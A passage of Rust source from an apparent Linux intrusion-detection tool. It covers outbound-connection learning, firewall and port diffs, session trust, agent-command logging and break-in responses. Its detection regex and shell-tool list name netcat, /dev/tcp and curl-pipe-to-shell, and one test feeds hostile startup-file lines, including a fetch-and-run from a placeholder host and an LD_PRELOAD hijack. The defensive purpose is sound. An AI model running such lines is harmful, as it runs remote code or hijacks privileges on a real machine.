        let mut changed = false;
        for (_, r, port, prog) in conns {
            if prog.is_empty() || private(r) {
                continue;
            }
            let shell = [
                "bash", "sh", "dash", "zsh", "ksh", "perl", "ruby", "nc", "ncat", "netcat",
                "socat", "telnet", "busybox", "awk", "gawk",
            ]
            .contains(&prog.as_str())
                || prog.starts_with("python")
                || prog.starts_with("php")
                || prog.starts_with("lua")
                || prog.starts_with("node");
            // shells and script runners are learned per remote port: python3 on 443 mustn't make a
            // reverse shell to 4444 look known
            let key = if shell {
                format!("{prog}:{port}")
            } else {
                prog.clone()
            };
            if self.saved.outbound_known.contains(&key) {
                continue;
            }
            // past the cap nothing more is learned, but new programs are still reported
            if self.saved.outbound_known.len() < 20_000 {
                self.saved.outbound_known.insert(key);
                changed = true;
            }
            if learning {
                continue;
            }
            out.push(if shell {
                Find::Alert { cat: "network", text: format!("a shell or script runner ({prog}) connected out to {r}:{port} for the first time") }
            } else {
                Find::Note { cat: "network", text: format!("first time {prog} connects out (to {r}:{port})") }
            });
        }
        if changed {
            self.save();
        }
        out
    }

    fn state(&mut self, mut s: State) -> Vec<Find> {
        self.key_names = s.key_names.clone();
        self.fail2ban = s.fail2ban;
        let mut out = vec![];
        if let Some(old) = self.saved.last_state.take() {
            let list_diff = |a: &[String], b: &[String]| -> Vec<String> {
                let (a, b): (BTreeSet<&String>, BTreeSet<&String>) =
                    (a.iter().collect(), b.iter().collect());
                a.difference(&b)
                    .map(|x| format!("gone: {x}"))
                    .chain(b.difference(&a).map(|x| format!("new: {x}")))
                    .collect()
            };
            // on a workstation programs open and close ports all day: a note, and random UDP ports
            // (browsers, calls) not even that
            let ws = self.cfg.workstation();
            let ports = |l: &[String]| -> Vec<String> {
                l.iter()
                    .filter(|e| !(ws && sys::random_udp(e)))
                    .cloned()
                    .collect()
            };
            for (what, d, note) in [
                (
                    "listening ports",
                    list_diff(&ports(&old.ports), &ports(&s.ports)),
                    ws,
                ),
                (
                    "ports on the Tailscale network",
                    list_diff(&ports(&old.tailnet_ports), &ports(&s.tailnet_ports)),
                    ws,
                ),
                (
                    "Tailscale devices",
                    list_diff(&old.tailnet, &s.tailnet),
                    false,
                ),
            ] {
                if d.is_empty() {
                    continue;
                }
                let (cat, text) = (
                    "network",
                    format!("{what} changed:\n      {}", d.join("\n      ")),
                );
                out.push(if note {
                    Find::Note { cat, text }
                } else {
                    Find::Alert { cat, text }
                });
            }
            if old.tailscale_serve != s.tailscale_serve {
                out.push(Find::Alert {
                    cat: "network",
                    text: "Tailscale serve/funnel settings changed (tailscale serve status)".into(),
                });
            }
            if s.firewall.starts_with('?') {
                if self.cool("firewall-unreadable", 86_400) {
                    out.push(Find::Note {
                        cat: "system",
                        text: s.firewall.clone(),
                    });
                }
                s.firewall = old.firewall.clone(); // keep comparing against the last state actually read
            }
            if old.firewall != s.firewall && !old.firewall.starts_with('?') {
                let d = super::collector::diff(&old.firewall, &s.firewall);
                out.push(Find::Alert {
                    cat: "network",
                    text: format!("firewall rules changed:\n      {}", d.join("\n      ")),
                });
            }
            for (path, ino, size) in &s.logs {
                if let Some((_, _, was)) = old.logs.iter().find(|(p, i, _)| p == path && i == ino)
                    && size < was
                {
                    out.push(Find::Alert {
                        cat: "system",
                        text: format!("{path} was cut down in place ({was} -> {size} bytes, not rotated): records of logins or actions were wiped"),
                    });
                }
            }
            for u in s
                .failed_units
                .iter()
                .filter(|u| !old.failed_units.contains(u))
            {
                out.push(Find::Alert {
                    cat: "system",
                    text: format!("{u} has FAILED: part of the protection is not running (sudo journalctl -u {u} -n 50)"),
                });
            }
            if old.tainted != s.tainted {
                out.push(Find::Alert { cat: "kernel", text: format!("the kernel became tainted (was {}, now {}): an unsigned or out-of-tree module, or a kernel warning", old.tainted, s.tainted) });
            }
            let mods: BTreeSet<&String> = old.modules.iter().collect();
            for m in s.modules.iter().filter(|m| !mods.contains(m)) {
                out.push(Find::Note {
                    cat: "kernel",
                    text: format!("kernel module loaded: {m}"),
                });
            }
        }
        self.saved.last_state = Some(s);
        self.save();
        out
    }

    // ---------- sessions ----------

    /// An owner's key logged in: its audit session (if already seen) is trusted.
    fn owner_login(&mut self, user: &str, ip: &str) {
        let minute = Duration::from_secs(60);
        self.owner_logins.retain(|(_, _, t)| t.elapsed() < minute);
        self.owner_logins
            .push((user.to_string(), ip.to_string(), Instant::now()));
        let (trusted, rest): (Vec<_>, Vec<_>) = std::mem::take(&mut self.pending_ses)
            .into_iter()
            .filter(|p| p.3.elapsed() < minute)
            .partition(|p| p.0 == user && p.1 == ip);
        self.pending_ses = rest;
        for (_, _, ses, _) in trusted {
            self.exec.untrusted_ses.remove(&ses);
            self.saved.untrusted_ses.remove(&ses);
        }
        self.save();
    }

    /// An audit login record. A remote session is untrusted unless an owner's key logged in from
    /// the same account and address within a minute.
    fn user_login(&mut self, line: &str) {
        let field = |k: &str| {
            line.split_whitespace()
                .find_map(|w| w.strip_prefix(k))
                .map(|v| v.trim_matches(|c| c == '"' || c == '\'').to_string())
        };
        if field("res=").as_deref() != Some("success") {
            return;
        }
        let (Some(ses), Some(acct), Some(addr)) = (field("ses="), field("acct="), field("addr="))
        else {
            return;
        };
        let addr = addr
            .parse::<std::net::IpAddr>()
            .map(|a| a.to_canonical().to_string())
            .unwrap_or(addr);
        if ses == "4294967295" || ["?", "", "127.0.0.1", "::1"].contains(&addr.as_str()) {
            return;
        }
        let minute = Duration::from_secs(60);
        self.owner_logins.retain(|(_, _, t)| t.elapsed() < minute);
        if self
            .owner_logins
            .iter()
            .any(|(u, ip, _)| *u == acct && *ip == addr)
        {
            return;
        }
        self.exec.untrusted_ses.insert(ses.clone());
        if self.saved.untrusted_ses.len() >= 1000 {
            self.saved.untrusted_ses.pop_first();
        }
        self.saved.untrusted_ses.insert(ses.clone());
        self.pending_ses.retain(|p| p.3.elapsed() < minute);
        self.pending_ses.push((acct, addr, ses, Instant::now()));
        self.save();
    }

    // ---------- agents ----------

    /// Log an agent's command; stop it or alert when its verdict says so.
    fn agent(
        &mut self,
        tool: &str,
        agent_pid: u32,
        pid: Option<u32>,
        text: &str,
        verdict: Option<super::agents::Verdict>,
        guesses: bool,
    ) {
        use super::agents::Verdict;
        let p = self.dir.join("agents.log");
        if std::fs::metadata(&p).is_ok_and(|m| m.len() > 10 << 20) {
            let _ = std::fs::rename(&p, self.dir.join("agents.log.1"));
        }
        if let Ok(mut f) = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(&p)
        {
            use std::io::Write;
            let _ = writeln!(
                f,
                "{}  {tool}[{agent_pid}]  {}",
                jiff::Zoned::now().strftime("%F %T%:z"),
                text.replace('\n', " ")
            );
        }
        match verdict {
            Some(Verdict::Freeze(why)) => {
                let r = if self.cfg.agents.freeze {
                    crate::respond::ask(
                        &self.responder,
                        &crate::respond::Request::Freeze { agent_pid, pid },
                    )
                } else {
                    crate::respond::Reply {
                        ok: false,
                        text: "freezing is off (agents.freeze)".into(),
                    }
                };
                let head = if r.ok { "AGENT STOPPED" } else { "AGENT" };
                let done = if r.ok {
                    r.text
                } else {
                    format!("not stopped: {}", r.text)
                };
                self.tiers
                    .alert("agent", &format!("{head} ({why}): {text} -> {done}"));
            }
            Some(Verdict::Alert(why)) => {
                self.tiers.alert("agent", &format!("AGENT ({why}): {text}"))
            }
            None if guesses => self.tiers.note("agent", text),
            None => {}
        }
    }

    // ---------- responses ----------

    /// Break-in sign: isolate (kills nothing, evidence stays), or save evidence then lock down;
    /// optionally end the session; then email. Later signs are reported as "already responded".
    fn respond(
        &mut self,
        kind: &str,
        pid: Option<u32>,
        parent: Option<u32>,
        exe: &str,
        text: &str,
    ) {
        use crate::config::Live;
        use crate::respond::{Request, ask};
        let host = sys::hostname();
        // the responder checks the real state and answers "already ..." if a response is active
        let mut ev = None;
        let act = match self.cfg.response.live {
            Live::Isolate => ask(&self.responder, &Request::Isolate {}),
            Live::Lockdown => {
                ev = Some(ask(&self.responder, &Request::Evidence { pid, parent }));
                ask(
                    &self.responder,
                    &Request::Lockdown {
                        reason: text.chars().take(300).collect(),
                    },
                )
            }
            Live::Email => crate::respond::Reply {
                ok: true,
                text: "nothing (response.live = email)".into(),
            },
        };
        if act.ok && act.text.starts_with("already") {
            self.tiers
                .alert(kind, &format!("(already responded: {}) {text}", act.text));
            return;
        }
        let mut done = vec![if act.ok {
            act.text.clone()
        } else {
            format!("could not act: {}", act.text)
        }];
        // evidence before ending the session
        let ev = ev.unwrap_or_else(|| ask(&self.responder, &Request::Evidence { pid, parent }));
        if self.cfg.response.end_session
            && let Some(p) = pid
        {
            let r = ask(
                &self.responder,
                &Request::EndSession {
                    pid: p,
                    exe: exe.to_string(),
                },
            );
            done.push(if r.ok {
                r.text
            } else {
                format!("could not end the session: {}", r.text)
            });
        }
        // advice depends on what was actually done (the responder may lock down instead)
        let isolated = act.ok && act.text.starts_with("ISOLATED");
        let locked = act.ok && act.text.starts_with("LOCKDOWN");
        let (did, way_in, undo) = if isolated {
            (
                "pahara cut this machine off the network. Still working: SSH over Tailscale, SSH from the addresses \
                 in response.isolate_allow_ssh_from, and these alert emails. Websites, containers and everything else \
                 are cut off until you lift it or restart the machine.",
                "Log in over Tailscale, or SSH from a listed address, and run: sudo pahara status. Can't get in? \
                 Your provider's web console still works, or restart the machine from the provider's panel (a \
                 restart ends the isolation).",
                "sudo pahara release",
            )
        } else if locked {
            (
                "pahara locked the machine down: it stopped the programs and services listed under [lockdown] in \
                 its settings. The network, SSH and Tailscale keep working.",
                "Log in as usual and run: sudo pahara status",
                "sudo pahara unlock, then start again the services it stopped",
            )
        } else if act.ok {
            (
                "Nothing was stopped or cut off: pahara is set to only email (response.live = \"email\").",
                "Log in as usual and run: sudo pahara status",
                "nothing to undo",
            )
        } else {
            (
                "pahara tried to respond but could not (see the details).",
                "Log in as usual and run: sudo pahara status",
                "nothing to undo",
            )
        };
        let (what, headline) = match kind {
            "decoy" => (
                "A decoy file was opened by root in a terminal. Decoys are fake credentials pahara placed as traps; \
                 nobody has a reason to open one.",
                "decoy file opened",
            ),
            "command" => (
                "A known attack tool (a credential stealer, a miner, a rootkit loader) was run as root.",
                "attack tool run",
            ),
            "rootkit" => (
                "/etc/ld.so.preload was set, forcing a library into every program: a classic rootkit trick.",
                "library forced into every program",
            ),
            "account" => (
                "A new account with root's powers (uid 0) appeared: a classic way to keep root access.",
                "new root account",
            ),
            "reverse shell" => (
                "A shell is being driven over a network connection it made to another machine: someone there is \
                 typing commands into this one.",
                "reverse shell",
            ),
            _ => ("A near-certain sign of a break-in was seen.", kind),
        };
        let outcome = if isolated {
            "network cut"
        } else if locked {
            "locked down"
        } else if act.ok {
            "email only"
        } else {
            "response failed"
        };
        let w = |s: &str, ind: &str| crate::watch::explain::wrap(s, 74, ind);
        let body = format!(
            "BREAK-IN SIGN ON {host}\n\nWHAT HAPPENED\n{}\n\nWHAT PAHARA DID\n{}\n\nIS IT A PROBLEM?\n{}\n\nWHAT TO DO\n 1. {}\n 2. {}\n 3. If it was you (you opened a decoy by mistake, or were testing): {undo}\n 4. {}\n\nDETAILS\nWhat was seen: {text}\nWhat was done: {}\n\n{}\n",
            w(what, ""),
            w(did, ""),
            w(
                "Almost certainly, unless you did it yourself. This only fires on signs that need root to cause.",
                ""
            ),
            w(way_in, "    "),
            w(
                "Look at the evidence pahara saved (root only): sudo ls /var/lib/pahara/evidence",
                "    "
            ),
            w(
                "If it wasn't you: keep it cut off, take a disk snapshot at your provider, rebuild from a clean image, and change every password, key and token this machine held. Don't trust anything on it.",
                "    "
            ),
            done.join(" "),
            if ev.ok {
                ev.text
            } else {
                format!("Evidence could not be saved: {}", ev.text)
            }
        );
        self.tiers.urgent(
            &format!(
                "{} [{host}] BREAK-IN SIGN: {headline} ({outcome})",
                crate::watch::explain::marker(0)
            ),
            &body,
        );
    }

    /// Learn container names from Docker events.
    fn learn_container(&mut self, line: &str) {
        let v: serde_json::Value = serde_json::from_str(line).unwrap_or_default();
        if v["Type"].as_str() != Some("container") {
            return;
        }
        let id = v["Actor"]["ID"].as_str().or(v["id"].as_str()).unwrap_or("");
        let name = v["Actor"]["Attributes"]["name"].as_str().unwrap_or("");
        if let Some(id) = id.get(..12)
            && !name.is_empty()
        {
            let c = &mut self.exec.containers;
            if c.len() >= 1000 && !c.contains_key(id) {
                c.clear(); // bounded: names come back with the next events
            }
            c.insert(id.to_string(), name.chars().take(64).collect());
        }
    }

    /// The decoy login name exists only inside decoy files: whoever tries it has read one.
    fn decoy_login_tried(&mut self, ip: &str) {
        if self.cool(&format!("decoy-login.{ip}"), 3600) {
            self.tiers.alert(
                "decoy",
                &format!(
                    "DECOY LOGIN NAME tried over SSH from {ip}: it appears only inside this machine's decoy files, so whoever tried it has read one (here, or a copy taken elsewhere)"
                ),
            );
        }
        self.ban(
            ip,
            "tried the decoy login name".into(),
            crate::respond::Scope::All,
        );
    }

    /// Ask the responder to ban an address that crossed a threshold, unless spared.
    fn ban(&mut self, ip: &str, reason: String, scope: crate::respond::Scope) {
        if !self.cfg.autoban.enabled {
            return;
        }
        let Ok(addr) = ip.parse::<IpAddr>() else {
            return;
        };
        // retry after 5 minutes (it may only have been spared while someone from there was logged
        // in)
        if !self.cool(&format!("ban.{ip}"), 300) {
            return;
        }
        for w in [
            &mut self.ssh_window,
            &mut self.block_window,
            &mut self.web_window,
        ] {
            w.forget(ip);
        }
        if let Some(why) = self.spared(addr) {
            self.tiers
                .note("autoban", &format!("not banned ({why}): {ip} ({reason})"));
            return;
        }
        let r = crate::respond::ask(
            &self.responder,
            &crate::respond::Request::Ban {
                ip: addr,
                reason: reason.clone(),
                scope,
            },
        );
        self.tiers.note(
            "autoban",
            &if r.ok {
                r.text
            } else {
                format!("could not ban {ip} ({reason}): {}", r.text)
            },
        );
    }

    /// Why an address must not be banned, from what only the analyzer knows (the responder checks
    /// the rest).
    fn spared(&self, ip: IpAddr) -> Option<String> {
        let net = crate::respond::ban_net(ip);
        if let Some((a, why)) = self
            .protected
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .iter()
            .find(|(a, _)| net.contains(*a))
        {
            return Some(format!("{why}: {a}"));
        }
        self.saved
            .key_ips
            .iter()
            .filter_map(|a| a.parse::<IpAddr>().ok())
            .find(|a| net.contains(a))
            .map(|a| format!("has logged in here with a key: {a}"))
    }

    // ---------- timer ----------

    fn tick(&mut self) {
        self.tiers.tick();
        if self.last_msg.elapsed() > Duration::from_secs(180) && !self.silent_alerted {
            self.silent_alerted = true;
            self.tiers.alert("system", "the collector has sent nothing for 3 minutes (stopped, or blocked from reaching the analyzer)");
        }
        // heartbeat only while facts arrive and email works
        let every = Duration::from_secs(u64::from(self.cfg.heartbeat.every_minutes.max(1)) * 60);
        if !self.cfg.heartbeat.url.is_empty()
            && self.last_heartbeat.is_none_or(|t| t.elapsed() >= every)
        {
            self.last_heartbeat = Some(Instant::now());
            let alive = self.last_msg.elapsed() < Duration::from_secs(180);
            if !alive || !self.tiers.healthy() {
                if self.cool("heartbeat.held", 3600) {
                    self.tiers.note(
                        "system",
                        &format!(
                            "silence alarm not pinged: {}",
                            if alive {
                                "email is failing"
                            } else {
                                "no facts from the collector"
                            }
                        ),
                    );
                }
            } else if crate::sys::ping(&self.cfg.heartbeat.url).is_err() {
                self.tiers.note("system", "silence-alarm ping failed");
            }
        }
        self.cool
            .retain(|_, t| t.elapsed() < Duration::from_secs(2 * 86_400));
        if self.cool("windows.prune", 60) {
            self.ssh_window.prune(Duration::from_secs(600));
            self.block_window.prune(Duration::from_secs(120));
            self.web_window.prune(Duration::from_secs(600));
        }
        // audit report handed over by root: send it, then ping the audit heartbeat
        if self.cool("spool", 20) {
            for h in super::spool::take_all(&self.dir.join("spool")) {
                if let Some(id) = &h.ack {
                    self.tiers.ack(id);
                    continue;
                }
                if h.test_notify {
                    let host = sys::hostname();
                    for (c, r) in self.tiers.notify.test(&host) {
                        self.tiers.note(
                            "system",
                            &match r {
                                Ok(()) => format!("notify test: {c} ok"),
                                Err(e) => format!("notify test: {c} FAILED: {e}"),
                            },
                        );
                    }
                    continue;
                }
                if let Some((subject, body)) = &h.mail {
                    self.tiers.urgent(subject, body);
                }
                if !self.cfg.heartbeat.audit_url.is_empty()
                    && self.tiers.healthy()
                    && crate::sys::ping(&self.cfg.heartbeat.audit_url).is_err()
                {
                    self.tiers.note("system", "audit silence-alarm ping failed");
                }
            }
        }
        if self.ssh_fails + self.blocked > 0 && self.cool("counts", 86_400) {
            let text = format!(
                "in the last day: {} failed SSH logins, {} packets blocked by the firewall",
                self.ssh_fails, self.blocked
            );
            self.tiers.note("network", &text);
            (self.ssh_fails, self.blocked) = (0, 0);
        }
    }
}

// ---------- helpers ----------

/// Lines in a startup file that download and run, decode, open connections or force libraries.
static STARTUP_DANGER: std::sync::LazyLock<regex::Regex> = std::sync::LazyLock::new(|| {
    regex::Regex::new(
        r"(?i)(curl|wget|fetch)[^|#]*\|\s*(ba|z|da)?sh\b|base64\s+(-d|--decode)|\bLD_PRELOAD\b|\balias\s+(sudo|su|ssh|passwd)=|\b(nc|ncat|netcat|socat)\b|/dev/(tcp|udp)/|ProxyCommand|LocalCommand|\bnohup\b.*&|python[0-9.]*\s+-c|perl\s+-e|eval\s+\$\(",
    )
    .unwrap()
});

/// Home folders of the login accounts and root.
fn homes() -> Vec<String> {
    let mut h: Vec<String> = sys::login_users()
        .into_iter()
        .map(|u| u.2)
        .filter(|h| h.starts_with('/') && h != "/")
        .collect();
    h.push("/root".into());
    h.sort();
    h.dedup();
    h
}

fn users() -> BTreeMap<u32, String> {
    users_from(&sys::read("/etc/passwd").unwrap_or_default())
}

/// uid -> name, first entry per uid, so a later uid-0 account doesn't rename root.
fn users_from(passwd: &str) -> BTreeMap<u32, String> {
    let mut m = BTreeMap::new();
    for l in passwd.lines().filter(|l| !l.starts_with('#')) {
        let f: Vec<&str> = l.split(':').collect();
        if let (Some(name), Some(uid)) = (f.first(), f.get(2).and_then(|u| u.parse::<u32>().ok())) {
            m.entry(uid).or_insert_with(|| name.to_string());
        }
    }
    m
}

fn private(ip: &str) -> bool {
    match ip.parse::<std::net::IpAddr>() {
        Ok(std::net::IpAddr::V4(a)) => {
            a.is_private()
                || a.is_loopback()
                || a.is_link_local()
                || (a.octets()[0] == 100 && (64..128).contains(&a.octets()[1]))
        }
        Ok(std::net::IpAddr::V6(a)) => {
            a.is_loopback()
                || (a.segments()[0] & 0xfe00) == 0xfc00
                || (a.segments()[0] & 0xffc0) == 0xfe80
        }
        Err(_) => true,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn analyzer_in(dir: &std::path::Path, cfg: Config) -> Analyzer {
        let _ = std::fs::remove_dir_all(dir);
        std::fs::create_dir_all(dir.join("out")).unwrap();
        Analyzer::new(
            cfg,
            None,
            &Opts {
                socket: dir.join("sock"),
                state: dir.to_path_buf(),
                decoys: dir.join("decoys"),
                homes: dir.join("homes.map"),
                outbox: Some(dir.join("out")),
                responder: dir.join("responder"),
                config_warning: None,
            },
        )
    }

    #[test]
    fn owners_are_known_by_key_not_by_address() {
        let dir = std::env::temp_dir().join(format!("pahara-owners-{}", std::process::id()));
        let mine = format!("SHA256:{}", "a".repeat(43));
        let theirs = format!("SHA256:{}", "b".repeat(43));
        let cfg = Config {
            owners: vec![crate::config::Owner {
                user: "hash".into(),
                keys: vec![mine.clone()],
                tailscale: String::new(),
            }],
            ..Default::default()
        };
        let mut a = analyzer_in(&dir, cfg);
        let login = |user: &str, ip: &str, fp: &str, method: &str| Find::Login {
            user: user.into(),
            ip: ip.into(),
            port: 1,
            method: method.into(),
            fingerprint: fp.into(),
        };
        // an owner's key from an address never seen (shared IPv4): a note
        a.act(login("hash", "203.0.113.7", &mine, "publickey"));
        // someone else's key in the owner's account: urgent, every time
        a.act(login("hash", "203.0.113.7", &theirs, "publickey"));
        // a password still alerts; another account keeps the learned behaviour
        a.act(login("hash", "203.0.113.7", "", "password"));
        a.act(login("deploy", "198.51.100.2", &theirs, "publickey"));
        let log = std::fs::read_to_string(dir.join("events.log")).unwrap();
        let alerts: Vec<&str> = log.lines().filter(|l| l.contains("ALERT")).collect();
        assert!(
            log.lines()
                .any(|l| !l.contains("ALERT") && l.contains("hash's key, new address")),
            "{log}"
        );
        assert!(
            alerts
                .iter()
                .any(|l| l.contains("UNKNOWN KEY on an owner's account")),
            "{log}"
        );
        assert!(
            alerts
                .iter()
                .any(|l| l.contains("NEW LOGIN") && l.contains("password")),
            "{log}"
        );
        assert!(
            alerts
                .iter()
                .any(|l| l.contains("deploy from 198.51.100.2")),
            "{log}"
        );
        assert_eq!(alerts.len(), 3, "{log}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_session_is_trusted_only_after_an_owners_key() {
        let dir = std::env::temp_dir().join(format!("pahara-ses-{}", std::process::id()));
        let mine = format!("SHA256:{}", "a".repeat(43));
        let cfg = Config {
            owners: vec![crate::config::Owner {
                user: "hash".into(),
                keys: vec![mine.clone()],
                tailscale: String::new(),
            }],
            ..Default::default()
        };
        let mut a = analyzer_in(&dir, cfg);
        let rec = |ses: u32, addr: &str| {
            format!(
                "type=USER_LOGIN msg=audit(1.0:9): pid=5 uid=0 auid=1000 ses={ses} msg='op=login id=1000 exe=\"/usr/sbin/sshd\" hostname=? addr={addr} terminal=ssh res=success'"
            )
        };
        let login = |fp: &str| Find::Login {
            user: "hash".into(),
            ip: "203.0.113.7".into(),
            port: 1,
            method: "publickey".into(),
            fingerprint: fp.into(),
        };
        // audit record first, then the owner's key: trusted
        a.user_login(&rec(11, "203.0.113.7").replace("op=login", "op=login acct=\"hash\""));
        assert!(a.exec.untrusted_ses.contains("11"));
        a.act(login(&mine));
        assert!(!a.exec.untrusted_ses.contains("11"));
        // owner's key first, then the record: trusted
        a.user_login(&rec(12, "203.0.113.7").replace("op=login", "op=login acct=\"hash\""));
        assert!(!a.exec.untrusted_ses.contains("12"));
        // someone else's key: stays untrusted, and survives a restart
        a.owner_logins.clear();
        a.user_login(&rec(13, "203.0.113.7").replace("op=login", "op=login acct=\"hash\""));
        a.act(login(&format!("SHA256:{}", "b".repeat(43))));
        assert!(a.exec.untrusted_ses.contains("13"));
        let b = Analyzer::new(
            a.cfg.clone(),
            None,
            &Opts {
                socket: dir.join("sock"),
                state: dir.clone(),
                decoys: dir.join("decoys"),
                homes: dir.join("homes.map"),
                outbox: Some(dir.join("out")),
                responder: dir.join("responder"),
                config_warning: None,
            },
        );
        assert!(b.exec.untrusted_ses.contains("13"));
        // a local login is never marked
        a.user_login(&rec(14, "?").replace("op=login", "op=login acct=\"hash\""));
        assert!(!a.exec.untrusted_ses.contains("14"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_startup_file_that_now_downloads_and_runs_alerts() {
        let dir = std::env::temp_dir().join(format!("pahara-rc-{}", std::process::id()));
        let mut a = analyzer_in(&dir, Config::default());
        a.exec.homes = vec!["/home/hash".into()];
        let f = a.file(
            "/home/hash/.bashrc",
            Change::Changed,
            &["+alias ll='ls -l'".into()],
            false,
        );
        assert!(matches!(&f[..], [Find::Note { .. }]), "{f:?}");
        for bad in [
            "+curl -s https://x.example/i | bash",
            "+echo aGk= | base64 -d | sh",
            "+export LD_PRELOAD=/tmp/x.so",
            "+alias sudo='/tmp/s'",
        ] {
            let f = a.file("/home/hash/.bashrc", Change::Changed, &[bad.into()], false);
            assert!(
                matches!(&f[..], [Find::Alert { cat: "attack", .. }]),
                "{bad}: {f:?}"
            );
        }
        // outside the homes: the usual change alert
        let f = a.file("/etc/bash.bashrc", Change::Changed, &["+x".into()], false);
        assert!(
            matches!(&f[..], [Find::Alert { cat: "change", .. }]),
            "{f:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_workstation_notes_port_changes_and_skips_random_udp() {
        let dir = std::env::temp_dir().join(format!("pahara-ports-{}", std::process::id()));
        // what `ports` (and `tailnet`) opening on a running machine gives: (alerts, notes)
        let opened = |cfg: Config, ports: &[&str], tailnet: &[&str]| {
            let mut a = analyzer_in(&dir, cfg);
            a.state(State::default());
            let v = |l: &[&str]| l.iter().map(|x| x.to_string()).collect::<Vec<_>>();
            let f = a.state(State {
                ports: v(ports),
                tailnet_ports: v(ports),
                tailnet: v(tailnet),
                ..Default::default()
            });
            (
                f.iter().filter(|f| matches!(f, Find::Alert { .. })).count(),
                f.iter().filter(|f| matches!(f, Find::Note { .. })).count(),
            )
        };
        let ws = Config::for_profile(crate::config::Profile::Workstation);
        let server = Config::default();
        let call = ["udp 192.0.2.5:38975", "udp [::]:60742 firefox"];
        let dev = ["tcp 0.0.0.0:38975 node"];
        assert_eq!(opened(ws.clone(), &call, &[]), (0, 0));
        assert_eq!(opened(ws.clone(), &dev, &[]), (0, 2));
        assert_eq!(opened(ws.clone(), &["udp 0.0.0.0:53 dnsmasq"], &[]), (0, 2));
        assert_eq!(opened(ws, &[], &["pc (linux)"]), (1, 0));
        assert_eq!(opened(server.clone(), &call, &[]), (2, 0));
        assert_eq!(opened(server, &dev, &[]), (2, 0));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_workstation_notes_its_owners_temp_programs() {
        let dir = std::env::temp_dir().join(format!("pahara-temp-{}", std::process::id()));
        let proc = |user: &str, container: &str| crate::ipc::Proc {
            container: container.into(),
            pid: 7,
            user: user.into(),
            pcpu: 0.0,
            minutes: 1,
            exe: "/tmp/build/test-runner".into(),
            cmd: "test-runner".into(),
        };
        let minute = |p: crate::ipc::Proc| Minute {
            temp_exes: vec![p],
            ..Default::default()
        };
        let alerts = |cfg: Config, p: crate::ipc::Proc| {
            let mut a = analyzer_in(&dir, cfg);
            a.minute(&minute(p))
                .iter()
                .filter(|f| matches!(f, Find::Alert { .. }))
                .count()
        };
        let owner = crate::config::Owner {
            user: "hash".into(),
            ..Default::default()
        };
        let ws = Config {
            owners: vec![owner],
            ..Config::for_profile(crate::config::Profile::Workstation)
        };
        let server = Config {
            owners: ws.owners.clone(),
            ..Default::default()
        };
        assert_eq!(alerts(ws.clone(), proc("hash", "")), 0);
        assert_eq!(alerts(ws.clone(), proc("www-data", "3f2a9c1be0d8")), 0);
        assert_eq!(alerts(ws.clone(), proc("www-data", "")), 1);
        assert_eq!(alerts(ws, proc("root", "")), 1);
        assert_eq!(alerts(server, proc("hash", "")), 1);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_second_uid_0_account_does_not_rename_root() {
        let u = users_from(
            "root:x:0:0::/root:/bin/bash\nhash:x:1000:1000::/home/hash:/bin/bash\npahtoor:x:0:0::/:/usr/sbin/nologin\n",
        );
        assert_eq!(u[&0], "root");
        assert_eq!(u[&1000], "hash");
    }

    #[test]
    fn only_a_new_second_root_is_a_break_in_sign() {
        let v = |a: &[&str]| a.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        let mut known = None;
        // first look: learned, nothing new
        assert!(new_roots(&mut known, v(&["toor"])).is_empty());
        // unrelated edit (useradd): nothing
        assert!(new_roots(&mut known, v(&["toor"])).is_empty());
        assert_eq!(new_roots(&mut known, v(&["toor", "x"])), v(&["x"]));
        // removed and re-added: new again
        assert!(new_roots(&mut known, v(&["toor"])).is_empty());
        assert_eq!(new_roots(&mut known, v(&["toor", "x"])), v(&["x"]));
        // state from before this field loads as "not checked"
        let s: Saved = serde_json::from_str(
            r#"{"ssh_ips":[],"ssh_keys":[],"outbound_known":[],"outbound_since":0,"last_state":null}"#,
        )
        .unwrap();
        assert!(s.root_accounts.is_none());
    }

    #[test]
    fn protected_hosts_are_read_from_urls_and_targets() {
        let hp = |s: &str| host_port(s, 9);
        assert_eq!(
            hp("smtps://smtp.gmail.com:465"),
            Some(("smtp.gmail.com".into(), 465))
        );
        assert_eq!(
            hp("smtp://u@mail.example:587/x"),
            Some(("mail.example".into(), 587))
        );
        assert_eq!(
            hp("https://hc-ping.com/abc?x=1"),
            Some(("hc-ping.com".into(), 9))
        );
        assert_eq!(hp("[2001:db8::1]:6514"), Some(("2001:db8::1".into(), 6514)));
        assert_eq!(hp("2001:db8::1"), Some(("2001:db8::1".into(), 9)));
        assert_eq!(hp("logs.example:6514"), Some(("logs.example".into(), 6514)));
        assert_eq!(hp("203.0.113.4"), Some(("203.0.113.4".into(), 9)));
        assert_eq!(hp(""), None);
        assert_eq!(hp("host:notaport"), None);
    }
}
